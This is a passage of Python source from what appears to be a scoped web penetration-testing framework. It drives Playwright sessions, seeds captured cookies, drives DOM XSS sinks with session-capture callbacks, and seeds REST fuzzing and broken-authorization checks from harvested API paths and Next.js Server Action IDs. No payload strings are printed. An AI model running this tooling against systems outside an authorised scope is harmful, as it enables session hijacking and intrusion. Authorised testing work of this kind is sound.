                    browser = p.chromium.launch(headless=headless)
                    context = browser.new_context()
                    drive_page = context.new_page()
                    # Seed cookies from capture so SPA auth sinks still resolve.
                    if cookie_objs:
                        try:
                            context.add_cookies(
                                [
                                    {
                                        "name": c.name,
                                        "value": c.value,
                                        "domain": c.domain
                                        or (urlparse(url).hostname or ""),
                                        "path": c.path or "/",
                                    }
                                    for c in cookie_objs
                                    if c.name
                                ]
                            )
                        except Exception:  # noqa: BLE001
                            pass
                    drive_page.goto(url, wait_until="domcontentloaded", timeout=30000)
                    sim_cookies = os.environ.get("BLAZAR_XSS_SIMULATE_COOKIES")
                    dom_drive = drive_dom_xss_sinks(
                        drive_page,
                        url,
                        sinks,
                        approved_targets=approved,
                        simulate_cookies=(
                            sim_cookies if sim_cookies not in (None, "") else None
                        ),
                        skip_playwright_n36=False,
                    )
                    browser.close()
            except Exception:  # noqa: BLE001
                dom_drive = classify_dom_xss_drive(sinks=sinks, attempted=False)
        else:
            dom_drive = classify_dom_xss_drive(sinks=sinks, attempted=False)

    result = classify_browser_outcome(
        cookie_header=header,
        spa_routes=spa_routes,
        network_apis=network_apis,
        server_actions=server_actions,
        dom_sinks=sinks,
        screenshot_path=screenshot_path,
        fail_open=fail_open,
        dom_drive=dom_drive,
    )
    result.cookies = cookie_objs
    result.cookie_header = header
    result.slot = (slot or "A").upper()
    result.navigated = navigated
    result.spa_routes = spa_routes
    result.network_apis = list(network_apis)
    result.server_actions = list(server_actions)
    result.network_requests = list(captured_requests)
    # N44: mine JSON keys from Network post bodies for REST property fuzz.
    try:
        from blazar_core.param_harvest import extract_json_keys_from_network

        _paths, json_keys = extract_json_keys_from_network(captured_requests)
        result.json_keys = list(json_keys)
        for p in _paths:
            if p not in result.network_apis:
                result.network_apis.append(p)
                if p not in network_apis:
                    network_apis.append(p)
    except Exception:  # noqa: BLE001
        result.json_keys = []
    result.dom_xss_candidate = bool(sinks) or bool(result.dom_xss_candidate)
    result.dom_xss_proven = bool(
        result.dom_xss_proven or (dom_drive.proven if dom_drive else False)
    )
    if dom_drive and dom_drive.xss_capture_tag:
        result.xss_capture_tag = dom_drive.xss_capture_tag
    result.playwright_used = used_pw and not fail_open
    result.fail_open = fail_open

    if header:
        apply_cookies_to_slot(header, slot=result.slot, session=session)

    return result


def stamp_browser_result(
    session: Any,
    result: BrowserSessionResult,
    *,
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> None:
    """Stamp session findings — never upgrades screenshot/cookie to Access."""
    if upsert_finding_fn is None:
        return
    note = result.note
    # Harden: refuse Access even if caller mis-sets flags.
    if result.access or result.proven:
        note = note + " (screenshot/cookie≠Access)"
    tag = result.tag or "browser_candidate"
    source = (
        "n46_dom_xss"
        if tag in {"dom_xss_proven", "dom_xss_candidate"} and result.dom_xss_proven
        else "n23_browser_session"
    )
    upsert_finding_fn(
        session,
        tag=tag,
        source=source,
        note=note,
    )
    if result.dom_xss_proven and tag != "dom_xss_proven":
        upsert_finding_fn(
            session,
            tag="dom_xss_proven",
            source="n46_dom_xss",
            note=note[:360] or "dom_xss_proven script executed",
        )
    if result.dom_xss_candidate and tag not in {"dom_xss_candidate", "dom_xss_proven"}:
        upsert_finding_fn(
            session,
            tag="dom_xss_candidate",
            source="n23_dom_xss",
            note="DOM XSS sink assist (signal≠Access until XSS oracle)",
        )
    # N36 stamp after N46 DOM drive capture.
    capture_tag = str(result.xss_capture_tag or "").strip().lower()
    if capture_tag in {"xss_session_captured", "xss_sink_no_cookie", "xss_capture_timeout"}:
        upsert_finding_fn(
            session,
            tag=capture_tag,
            source="n46_n36_callback",
            note=(
                f"{capture_tag} after SPA DOM XSS drive "
                f"(callback; {'Access' if capture_tag == 'xss_session_captured' else '≠Access alone'})"
            )[:360],
        )
    # N35/N38: SPA routes + network/actions → content_paths hint (still ≠ Access).
    if result.spa_routes:
        routes_note = ", ".join(str(r) for r in result.spa_routes[:20])
        upsert_finding_fn(
            session,
            tag="spa_routes",
            source="n35_spa_seed",
            note=f"SPA routes (screenshot≠Access): {routes_note}"[:360],
        )
    if result.network_apis:
        api_note = ", ".join(str(a) for a in result.network_apis[:24])
        upsert_finding_fn(
            session,
            tag="spa_network_graph",
            source="n38_spa_network",
            note=(
                f"SPA network API graph (signal≠Access): {api_note}"
            )[:360],
        )
    if result.server_actions:
        act_note = ", ".join(str(a) for a in result.server_actions[:16])
        upsert_finding_fn(
            session,
            tag="server_action_ids",
            source="n38_server_action",
            note=(
                f"next-action/Server Action IDs (signal≠Access): {act_note}"
            )[:360],
        )
    # N44: OpenAPI-less REST property fuzz from Network JSON + API graph.
    if result.network_apis or result.json_keys or result.network_requests:
        try:
            from blazar_core.param_harvest import stamp_rest_param_fuzz

            stamp_rest_param_fuzz(
                session,
                api_paths=list(result.network_apis or []),
                observed_keys=list(result.json_keys or []),
                network_requests=list(result.network_requests or []),
                upsert_finding_fn=upsert_finding_fn,
                source="n44_browser_network",
            )
        except Exception:  # noqa: BLE001 — fail-open
            pass


def spa_matrix_seed(
    session: Any,
    origin: str,
    *,
    approved_targets: Sequence[str] | None = None,
    driver: Any | None = None,
    page_factory: Callable[..., Any] | None = None,
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> dict[str, Any]:
    """N35/N38: Playwright fail-open crawl → force-seed N31 matrix cells.

    N38 adds Network API graph + ``next-action`` / Server Action IDs as attack
    surface cells (OWASP: call actions/route handlers directly).

    Missing Playwright → HUD skip (``browser_fail_open``), never blocks recon.
    Screenshot/cookie/network graph ≠ Access (U1).
    """
    approved = list(approved_targets or [])
    result = run_browser_session(
        origin,
        approved_targets=approved,
        session=session,
        driver=driver,
        page_factory=page_factory,
    )
    if upsert_finding_fn is not None:
        stamp_browser_result(session, result, upsert_finding_fn=upsert_finding_fn)
    seeded = 0
    if result.fail_open or result.tag == "browser_refused":
        return {
            "ok": False,
            "fail_open": bool(result.fail_open),
            "tag": result.tag,
            "seeded": 0,
            "access": False,
            "note": result.note,
            "spa_routes": list(result.spa_routes or []),
            "network_apis": list(result.network_apis or []),
            "server_actions": list(result.server_actions or []),
        }
    try:
        from blazar_core.coverage_matrix import (
            force_seed_coverage_matrix,
            force_seed_spa_routes,
        )
        from blazar_core.param_harvest import harvest_session_findings

        # Mine query params from navigated URLs for matrix fanout.
        params: list[str] = []
        for nav in (
            list(result.navigated or [])
            + list(result.spa_routes or [])
            + list(result.network_apis or [])
        ):
            parsed = urlparse(str(nav))
            if parsed.query:
                for pname in parse_qs(parsed.query):
                    if pname and pname not in params:
                        params.append(pname)
        routes = list(result.spa_routes or [])
        for n in result.navigated or []:
            p = urlparse(str(n)).path
            if p and p not in ("/", ""):
                routes.append(p)
        # Network API paths are first-class SPA surface (N38).
        for api in result.network_apis or []:
            if api and api not in routes:
                routes.append(api)
        seeded = force_seed_spa_routes(
            session,
            routes=routes,
            params=params,
            server_actions=list(result.server_actions or []),
            network_apis=list(result.network_apis or []),
            approved_targets=approved,
            source="spa_playwright",
        )
        try:
            session.n38_last_seeded = int(seeded)
            session.n38_network_apis = len(result.network_apis or [])
            session.n38_server_actions = len(result.server_actions or [])
        except Exception:  # noqa: BLE001
            pass
        if upsert_finding_fn is not None:
            try:
                harvest_session_findings(session, upsert_finding_fn=upsert_finding_fn)
            except Exception:  # noqa: BLE001
                pass
            # N44: REST fuzz from captured Network + BFLA cell seed stamp.
            try:
                from blazar_core.param_harvest import stamp_rest_param_fuzz

                stamp_rest_param_fuzz(
                    session,
                    api_paths=list(result.network_apis or []),
                    observed_keys=list(result.json_keys or []),
                    network_requests=list(result.network_requests or []),
                    upsert_finding_fn=upsert_finding_fn,
                    source="n44_spa_network",
                )
            except Exception:  # noqa: BLE001
                pass
            try:
                from blazar_core.authz_matrix import (
                    harvest_bfla_cells,
                    stamp_bfla_candidate,
                )

                bfla_cells = harvest_bfla_cells(
                    base_url=origin,
                    paths=list(result.network_apis or []) + list(routes or []),
                    findings=getattr(session, "findings", None),
                    limit=12,
                )
                stamp_bfla_candidate(
                    session,
                    cells=bfla_cells,
                    upsert_finding_fn=upsert_finding_fn,
                )
            except Exception:  # noqa: BLE001
                pass
        force_seed_coverage_matrix(session, approved_targets=approved)
    except Exception as exc:  # noqa: BLE001 — fail-open
        return {
            "ok": False,
            "fail_open": True,
            "tag": "spa_seed_fail_open",
            "seeded": 0,
            "access": False,
            "note": f"spa matrix seed fail-open ({type(exc).__name__}: {exc})",
            "spa_routes": list(result.spa_routes or []),
            "network_apis": list(result.network_apis or []),
            "server_actions": list(result.server_actions or []),
        }
    return {
        "ok": True,
        "fail_open": False,
        "tag": result.tag,
        "seeded": seeded,
        "access": False,
        "note": result.note,
        "spa_routes": list(result.spa_routes or []),
        "network_apis": list(result.network_apis or []),
        "server_actions": list(result.server_actions or []),
    }


def browser_session_recipes(
    origin: str,
    *,
    tags: set[str] | None = None,
) -> list[dict[str, str]]:
    """CONFIRM recipes for browser/SPA session (N23)."""
    tags = tags or set()
    if "browser_session_ok" in tags and "dom_xss_candidate" in tags:
        return []
    origin = origin.rstrip("/") + "/"
    return [
        {
            "tool": "blazar-attack",
            "cmd": f"blazar-attack browser {origin}",
            "gate": "confirm",
            "why": (
                "N23 Playwright SPA session — capture cookies→A/B/C; "
                "DOM XSS assist; screenshot≠Access (CONFIRM)"
            ),
            "path": "/",
            "vector": "browser_session",
        }
    ]


def n23_hud_counters(session: Any, tags_raw: set[str]) -> dict[str, Any]:
    """HUD `n23` block — browser availability + cookie slots + DOM candidate."""
    cookie_a = bool(str(getattr(session, "http_cookie", "") or "").strip())
    cookie_b = bool(str(getattr(session, "http_cookie_b", "") or "").strip())
    cookie_c = bool(str(getattr(session, "http_cookie_c", "") or "").strip())
    return {
        "playwright_available": playwright_available(),
        "fail_open": "browser_fail_open" in tags_raw,
        "session_ok": "browser_session_ok" in tags_raw,
        "dom_xss_candidate": "dom_xss_candidate" in tags_raw,
        "dom_xss_proven": "dom_xss_proven" in tags_raw,
        "cookie_a": cookie_a,
        "cookie_b": cookie_b,
        "cookie_c": cookie_c,
        "refused_oos": "browser_refused" in tags_raw,
        "access_from_screenshot": False,  # U1 honesty — never true from N23 alone
    }


def n46_hud_counters(session: Any, tags_raw: set[str] | None = None) -> dict[str, Any]:
    """HUD `n46` — SPA DOM XSS deepen + Next/React CVE + CF pacing."""
    tags = {t.lower() for t in (tags_raw or set())}
    if not tags and session is not None:
        try:
            tags = {
                str(f.get("tag") or "").lower()
                for f in (getattr(session, "findings", None) or [])
                if isinstance(f, dict)
            }
        except Exception:  # noqa: BLE001
            tags = set()
    cf_paused = False
    cf_hint = ""
    try:
        from blazar_core.circuit_breaker import (
            BREAKER_CF_CHALLENGE,
            breaker_state,
            pause_hint,
        )

        cf_paused = breaker_state(session) == BREAKER_CF_CHALLENGE
        if cf_paused:
            cf_hint = pause_hint(session)[:160]
    except Exception:  # noqa: BLE001
        cf_paused = "circuit_cf_challenge" in tags or "cf_challenge" in tags
    return {
        "dom_xss_candidate": "dom_xss_candidate" in tags,
        "dom_xss_proven": "dom_xss_proven" in tags,
        "xss_session_captured": "xss_session_captured" in tags,
        "dom_drive_enabled": dom_xss_drive_enabled(),
        "nextjs_cve_registry": True,
        "cf_challenge_paused": cf_paused,
        "cf_recon_continue": cf_paused,
        "cf_hint": cf_hint
        or (
            "CF paused attack fanout; recon continue"
            if cf_paused
            else ""
        ),
        "candidate_is_access": False,
        "cf_is_access": False,
        "burp": False,
    }


def n38_hud_counters(session: Any, tags_raw: set[str] | None = None) -> dict[str, Any]:
    """HUD `n38` — SPA Network / Server Action matrix seed status."""
    tags = tags_raw if tags_raw is not None else set()
    if not tags and session is not None:
        try:
            tags = {
                str(f.get("tag", "")).lower()
                for f in (getattr(session, "findings", None) or [])
                if isinstance(f, dict)
            }
        except Exception:  # noqa: BLE001
            tags = set()
    skip = (
        "spa_matrix_seed_skip" in tags
        or "browser_fail_open" in tags
        or not playwright_available()
    )
    return {
        "playwright_available": playwright_available(),
        "fail_open_skip": skip and "spa_matrix_seed_done" not in tags,
        "seeded": "spa_matrix_seed_done" in tags or int(getattr(session, "n38_last_seeded", 0) or 0) > 0,
        "seeded_cells": int(getattr(session, "n38_last_seeded", 0) or 0),
        "network_apis": int(getattr(session, "n38_network_apis", 0) or 0),
        "server_actions": int(getattr(session, "n38_server_actions", 0) or 0),
        "network_graph": "spa_network_graph" in tags,
        "server_action_ids": "server_action_ids" in tags,
        "cookie_is_access": False,
        "access_from_network_graph": False,
    }


__all__ = [
    "BrowserCookie",
    "BrowserSessionResult",
    "DomXssDriveResult",
    "apply_cookies_to_slot",
    "browser_session_recipes",
    "build_dom_xss_drive_urls",
    "classify_browser_outcome",
    "classify_dom_xss_drive",
    "cookies_to_header",
    "detect_dom_xss_sinks",
    "dom_xss_drive_enabled",
    "drive_dom_xss_sinks",
    "harvest_network_api_graph",
    "harvest_server_actions_from_requests",
    "host_in_scope",
    "n23_hud_counters",
    "n38_hud_counters",
    "n46_hud_counters",
    "note_is_browser_signal_only",
    "parse_server_action_ids",
    "playwright_available",
    "run_browser_session",
    "spa_matrix_seed",
    "stamp_browser_result",
]
